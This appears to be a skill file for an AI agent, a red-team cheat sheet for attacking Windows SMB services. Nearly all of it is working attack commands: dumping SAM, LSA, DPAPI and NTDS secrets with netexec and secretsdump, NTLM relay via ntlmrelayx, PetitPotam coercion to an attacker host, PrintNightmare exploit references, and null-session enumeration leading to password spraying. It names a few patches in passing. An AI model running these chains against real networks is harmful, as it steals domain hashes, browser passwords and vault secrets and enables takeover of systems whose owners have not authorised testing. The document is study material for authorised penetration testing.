---
name: svc-smb
description: SMB gotchas — DPAPI dump trap, relay when signing disabled, credential dump order. Use when SMB is found. Triggers - ports 445/139, signing:False, null session, EternalBlue MS17-010, PetitPotam.
---

# SMB — Gotchas & Attack Chains

## DPAPI dump trap
`netexec smb HOST -u USER -p PASS --dpapi` bare = FULL dump (browser passwords, vault, cookies, Credential Manager).
Adding subcommands (`cookies`, `nosystem`, `wifi`) **LIMITS** output. Always bare `--dpapi` first.

## Credential dump order (with local admin)
Run ALL, in order — each gets different secrets:
1. `--sam` — local hashes
2. `--lsa` — service passwords, cached domain creds
3. `--dpapi` — user secrets (browser, vault, Credential Manager)
4. `--ntds` — DC only, all domain hashes
Fallback: `secretsdump.py DOMAIN/USER:PASS@HOST`

## SMB relay (signing disabled)
Check: `netexec smb TARGET` → if "signing: False" → relay is possible.
Generate target list: `netexec smb SUBNET --gen-relay-list relay.txt`
Relay: `impacket-ntlmrelayx -tf relay.txt -smb2support`
Trigger auth: Responder, mitm6, PetitPotam, PrinterBug.

## EternalBlue (MS17-010)
Windows 7 / Server 2008 R2 / Server 2012 (unpatched). Confirm: `nmap --script smb-vuln-ms17-010 -p 445 TARGET`.

## PrintNightmare (CVE-2021-34527 / CVE-2021-1675)
Windows Print Spooler RCE via RPC. `rpcdump.py TARGET | grep -i spool` → `cube0x0/CVE-2021-1675` or `cube0x0/CVE-2021-34527`. Patch: KB5004945+. Check GPO `Turn off printing` for mitigation status.

## PetitPotam (CVE-2021-36942 / CVE-2022-26923 / CVE-2022-37967)
Coerce DC NTLM auth via MS-EFSRPC. `PetitPotam.py <attacker> <target>` → capture with Responder/ntlmrelayx → relay to ADCS (ESC8) or LDAP. Patched by KB5005413+ and `LdapEnforceChannelBinding=1` / `LdapServerIntegrity=2`.

## Null session → spray chain
`enum4linux-ng -A TARGET`, `rpcclient -U '' -N TARGET -c 'enumdomusers'`.
If null session works → user list → AS-REP roast / password spray.
